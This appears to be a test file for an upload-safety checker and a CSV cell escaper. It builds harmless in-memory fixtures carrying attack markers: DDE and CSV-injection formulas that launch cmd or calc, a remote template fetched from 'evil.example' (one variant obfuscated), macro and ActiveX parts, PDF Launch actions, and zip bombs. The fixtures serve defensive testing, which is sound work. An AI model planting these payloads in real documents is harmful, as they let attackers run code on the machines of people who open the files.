// Upload safety checks (src/lib/file-safety.ts) and safe CSV cells (src/lib/csv.ts).
// Every fixture is built in memory: harmless files carrying the *markers* of each trick,
// never real malware.
import { test } from "node:test"
import assert from "node:assert/strict"
import { crc32, deflateRawSync } from "node:zlib"
import * as XLSX from "xlsx"
import { PDFDocument, PDFName, PDFString } from "pdf-lib"
import { inspectFile, ZIP_LIMITS } from "../../src/lib/file-safety.ts"
import { csvCell } from "../../src/lib/csv.ts"

// --- A tiny zip writer, so sizes can also be faked for the zip-bomb cases. ---------------
function zip(files, { fakeSize } = {}) {
  const locals = []
  const central = []
  let offset = 0
  for (const [name, content] of Object.entries(files)) {
    const data = typeof content === "string" ? Buffer.from(content) : Buffer.from(content)
    const packed = deflateRawSync(data)
    const nameBytes = Buffer.from(name)
    const size = fakeSize ?? data.length
    const local = Buffer.alloc(30)
    local.writeUInt32LE(0x04034b50, 0)
    local.writeUInt16LE(20, 4)
    local.writeUInt16LE(8, 8)
    local.writeUInt32LE(crc32(data), 14)
    local.writeUInt32LE(packed.length, 18)
    local.writeUInt32LE(size, 22)
    local.writeUInt16LE(nameBytes.length, 26)
    const dir = Buffer.alloc(46)
    dir.writeUInt32LE(0x02014b50, 0)
    dir.writeUInt16LE(20, 4)
    dir.writeUInt16LE(20, 6)
    dir.writeUInt16LE(8, 10)
    dir.writeUInt32LE(crc32(data), 16)
    dir.writeUInt32LE(packed.length, 20)
    dir.writeUInt32LE(size, 24)
    dir.writeUInt16LE(nameBytes.length, 28)
    dir.writeUInt32LE(offset, 42)
    locals.push(local, nameBytes, packed)
    central.push(dir, nameBytes)
    offset += 30 + nameBytes.length + packed.length
  }
  const dirBytes = Buffer.concat(central)
  const end = Buffer.alloc(22)
  end.writeUInt32LE(0x06054b50, 0)
  const count = Object.keys(files).length
  end.writeUInt16LE(count, 8)
  end.writeUInt16LE(count, 10)
  end.writeUInt32LE(dirBytes.length, 12)
  end.writeUInt32LE(offset, 16)
  return new Uint8Array(Buffer.concat([...locals, dirBytes, end]))
}

const TYPES = `<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>`
const ROOT_RELS = `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>`
const doc = (body) => `<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>${body}</w:body></w:document>`
const docx = (extra = {}, body = "<w:p><w:r><w:t>Hello</w:t></w:r></w:p>") =>
  zip({ "[Content_Types].xml": TYPES, "_rels/.rels": ROOT_RELS, "word/document.xml": doc(body), ...extra })

/** An OLE compound file with the given streams, e.g. { "/WordDocument": bytes }. */
function cfb(streams) {
  const file = XLSX.CFB.utils.cfb_new()
  for (const [path, content] of Object.entries(streams)) XLSX.CFB.utils.cfb_add(file, path, Buffer.from(content))
  return new Uint8Array(XLSX.CFB.write(file, { type: "buffer" }))
}

async function pdf(edit) {
  const d = await PDFDocument.create()
  d.addPage([200, 200])
  if (edit) await edit(d)
  return d.save() // object streams on, so dictionaries end up compressed
}

const accepted = async (ext, bytes) => assert.deepEqual(await inspectFile(ext, bytes), { ok: true })
async function rejected(ext, bytes, pattern) {
  const result = await inspectFile(ext, bytes)
  assert.equal(result.ok, false, "expected the file to be rejected")
  assert.match(result.reason, pattern)
}

// --- Should pass ----------------------------------------------------------------------
test("clean Word, Excel and PowerPoint files are accepted", async () => {
  await accepted("docx", docx())
  const wb = XLSX.utils.book_new()
  XLSX.utils.book_append_sheet(wb, XLSX.utils.aoa_to_sheet([["Name", "Total"], ["A", 1], ["B", { f: "SUM(B2:B2)" }], ["note", "a|b!c"]]), "Sheet1")
  await accepted("xlsx", new Uint8Array(XLSX.write(wb, { bookType: "xlsx", type: "buffer" })))
  await accepted("xls", new Uint8Array(XLSX.write(wb, { bookType: "biff8", type: "buffer" })))
  await accepted("pptx", zip({ "[Content_Types].xml": TYPES.replace("word", "ppt"), "ppt/slides/slide1.xml": "<p:sld/>" }))
})

test("an ordinary embedded object (an Excel table inside Word) is accepted", async () => {
  await accepted("docx", docx({ "word/embeddings/oleObject1.bin": cfb({ "/Workbook": "data", "/\x01CompObj": "x" }) }))
})

test("a normal external hyperlink is accepted", async () => {
  const rels = `<Relationships><Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.com" TargetMode="External"/></Relationships>`
  await accepted("docx", docx({ "word/_rels/document.xml.rels": rels }))
})

test("clean PDFs, and PDF forms that use JavaScript, are accepted", async () => {
  await accepted("pdf", await pdf())
  await accepted(
    "pdf",
    await pdf((d) => d.catalog.set(PDFName.of("OpenAction"), d.context.obj({ Type: "Action", S: "JavaScript", JS: PDFString.of("app.alert('hi')") })))
  )
})

test("a PDF that can't be parsed is still accepted", async () => {
  await accepted("pdf", new TextEncoder().encode("%PDF-1.4\nnot really a pdf"))
})

test("images and CSV are not inspected", async () => {
  await accepted("png", new Uint8Array([0x89, 0x50, 0x4e, 0x47]))
  await accepted("csv", new TextEncoder().encode("=cmd|' /C calc'!A0"))
})

// --- Should be rejected: modern Office -----------------------------------------------------
test("macros: a vbaProject.bin part", async () => {
  await rejected("docx", docx({ "word/vbaProject.bin": "x" }), /contains macros/)
})

test("macros: a macro-enabled file renamed to .xlsx", async () => {
  const types = TYPES.replace("wordprocessingml.document.main+xml", "").replace("/word/document.xml", "/xl/workbook.xml").replace("application/vnd.openxmlformats-officedocument.", "application/vnd.ms-excel.sheet.macroEnabled.main+xml")
  await rejected("xlsx", zip({ "[Content_Types].xml": types, "xl/workbook.xml": "<workbook/>" }), /Excel file contains macros/)
})

test("macros: Excel 4.0 macro sheets in an .xlsx", async () => {
  await rejected("xlsx", zip({ "[Content_Types].xml": TYPES, "xl/macrosheets/sheet1.xml": "<xm/>" }), /contains macros/)
})

test("ActiveX controls", async () => {
  await rejected("docx", docx({ "word/activeX/activeX1.xml": "<ax/>" }), /ActiveX/)
})

test("remote template injection", async () => {
  const rels = `<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>`
  await rejected("docx", docx({ "word/_rels/settings.xml.rels": rels }), /loads content from somewhere else/)
})

test("remote template hidden with character references", async () => {
  const rels = `<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attached&#84;emplate" Target="http://evil.example/t.dotm" TargetMode="&#69;xternal"/></Relationships>`
  await rejected("docx", docx({ "word/_rels/settings.xml.rels": rels }), /loads content from somewhere else/)
})

test("DDE field, including one split across runs", async () => {
  await rejected("docx", docx({}, `<w:p><w:r><w:instrText> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc"</w:instrText></w:r></w:p>`), /DDE/)
  await rejected("docx", docx({}, `<w:p><w:r><w:instrText> DD</w:instrText></w:r><w:r><w:instrText>EAUTO x y</w:instrText></w:r></w:p>`), /DDE/)
  await rejected("docx", docx({}, `<w:p><w:fldSimple w:instr=" DDE cmd x"/></w:p>`), /DDE/)
})

test("DDE in Excel: a ddeLink and a DDE formula", async () => {
  await rejected("xlsx", zip({ "[Content_Types].xml": TYPES, "xl/externalLinks/externalLink1.xml": `<externalLink><ddeLink ddeService="cmd" ddeTopic="/c calc"/></externalLink>` }), /DDE/)
  await rejected("xlsx", zip({ "[Content_Types].xml": TYPES, "xl/worksheets/sheet1.xml": `<worksheet><sheetData><row><c r="A1"><f>cmd|' /C calc'!A0</f></c></row></sheetData></worksheet>` }), /DDE/)
})

test("PowerPoint: a button that runs a program, and one that runs a macro", async () => {
  await rejected("pptx", zip({ "[Content_Types].xml": TYPES, "ppt/slides/slide1.xml": `<p:sld><a:hlinkClick r:id="rId2" action="ppaction://program"/></p:sld>` }), /runs a program/)
  await rejected("pptx", zip({ "[Content_Types].xml": TYPES, "ppt/slides/slide1.xml": `<p:sld><a:hlinkClick action="ppaction://macro?name=Run"/></p:sld>` }), /contains macros/)
})

test("an embedded package (Ole10Native) that can carry a program", async () => {
  await rejected("docx", docx({ "word/embeddings/oleObject1.bin": cfb({ "/\x01Ole10Native": "MZ fake exe" }) }), /packaged inside it/)
})

test("zip bombs: too many entries, too large unpacked, and a size that lies", async () => {
  const many = {}
  for (let i = 0; i <= ZIP_LIMITS.maxEntries; i++) many[`f${i}.xml`] = ""
  await rejected("docx", zip(many), /far larger once unpacked/)
  await rejected("docx", zip({ "a.xml": "x", "b.xml": "y" }, { fakeSize: 200 * 1024 * 1024 }), /far larger once unpacked/)
  // Claims 10 bytes but really unpacks to 1 MB: the capped unpack stops it.
  await rejected("docx", zip({ "[Content_Types].xml": "x".repeat(1024 * 1024) }, { fakeSize: 10 }), /looks damaged/)
})

test("a file that isn't really a zip", async () => {
  await rejected("docx", new Uint8Array([0x50, 0x4b, 0x03, 0x04, 1, 2, 3]), /looks damaged/)
})

// --- Should be rejected: old Office -------------------------------------------------------
test("old Word and Excel files with VBA macros", async () => {
  await rejected("doc", cfb({ "/WordDocument": "x", "/Macros/VBA/dir": "y" }), /Word file contains macros.*\.docx/)
  await rejected("xls", cfb({ "/Workbook": "x", "/_VBA_PROJECT_CUR/VBA/dir": "y" }), /Excel file contains macros/)
})

/** An .xls Workbook stream with one BoundSheet record of the given sheet type. */
function xlsWithSheetType(sheetType, extra = []) {
  const record = (type, body) => {
    const h = Buffer.alloc(4)
    h.writeUInt16LE(type, 0)
    h.writeUInt16LE(body.length, 2)
    return Buffer.concat([h, Buffer.from(body)])
  }
  const stream = Buffer.concat([
    record(0x0809, Buffer.alloc(16)), // BOF
    ...extra,
    record(0x0085, Buffer.from([0, 0, 0, 0, 0, sheetType, 6, 0, ...Buffer.from("Macro1")])),
    record(0x000a, Buffer.alloc(0)), // EOF
  ])
  return cfb({ "/Workbook": stream })
}

test("old Excel files with Excel 4.0 macro sheets, and encrypted ones", async () => {
  await accepted("xls", xlsWithSheetType(0x00))
  await rejected("xls", xlsWithSheetType(0x01), /contains macros/)
  const filePass = Buffer.concat([Buffer.from([0x2f, 0x00, 0x02, 0x00]), Buffer.from([1, 0])])
  await rejected("xls", xlsWithSheetType(0x00, [filePass]), /Password-protected/)
})

test("old PowerPoint files with a VBA project", async () => {
  const main = Buffer.concat([Buffer.alloc(40, 0x11), Buffer.from([0x0f, 0x00, 0xff, 0x03, 8, 0, 0, 0, 0x02, 0x00, 0x00, 0x04, 0, 0, 0, 0]), Buffer.alloc(8)])
  await rejected("ppt", cfb({ "/PowerPoint Document": main }), /PowerPoint file contains macros/)
  await accepted("ppt", cfb({ "/PowerPoint Document": Buffer.alloc(64, 0x11) }))
})

test("an old Office file with an embedded package", async () => {
  await rejected("doc", cfb({ "/WordDocument": "x", "/ObjectPool/_1234/\x01Ole10Native": "MZ" }), /packaged inside it/)
})

test("an old Office file whose structure is broken", async () => {
  await rejected("doc", new Uint8Array([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1, 0, 0]), /looks damaged/)
})

// --- Should be rejected: PDF -----------------------------------------------------------------
test("a PDF with an attached file", async () => {
  await rejected("pdf", await pdf((d) => d.attach(new TextEncoder().encode("hello"), "note.txt", { mimeType: "text/plain" })), /files attached/)
})

test("a PDF with a Launch link, and with a Launch action on open", async () => {
  await rejected(
    "pdf",
    await pdf((d) => {
      const link = d.context.obj({ Type: "Annot", Subtype: "Link", Rect: [0, 0, 50, 50], A: { S: "Launch", F: "calc.exe" } })
      d.getPage(0).node.set(PDFName.of("Annots"), d.context.obj([d.context.register(link)]))
    }),
    /open programs/
  )
  await rejected("pdf", await pdf((d) => d.catalog.set(PDFName.of("OpenAction"), d.context.obj({ S: "Launch", F: "cmd.exe" }))), /open programs/)
})

// --- CSV --------------------------------------------------------------------------------------
test("CSV cells that Excel would run as formulas are made plain text", () => {
  assert.equal(csvCell("=cmd|' /C calc'!A0"), "'=cmd|' /C calc'!A0")
  assert.equal(csvCell("+1"), "'+1")
  assert.equal(csvCell("-2+3"), "'-2+3")
  assert.equal(csvCell("@SUM(A1)"), "'@SUM(A1)")
  assert.equal(csvCell('=HYPERLINK("http://x","y")'), `"'=HYPERLINK(""http://x"",""y"")"`)
  assert.equal(csvCell("\t=1"), "'\t=1")
})

test("ordinary CSV cells are unchanged", () => {
  assert.equal(csvCell("Ram Kumar"), "Ram Kumar")
  assert.equal(csvCell("a, b"), '"a, b"')
  assert.equal(csvCell(-1.5), "-1.5")
  assert.equal(csvCell(7), "7")
  assert.equal(csvCell(null), "")
  assert.equal(csvCell(undefined), "")
  assert.equal(csvCell({ a: 1 }), '"{""a"":1}"')
})
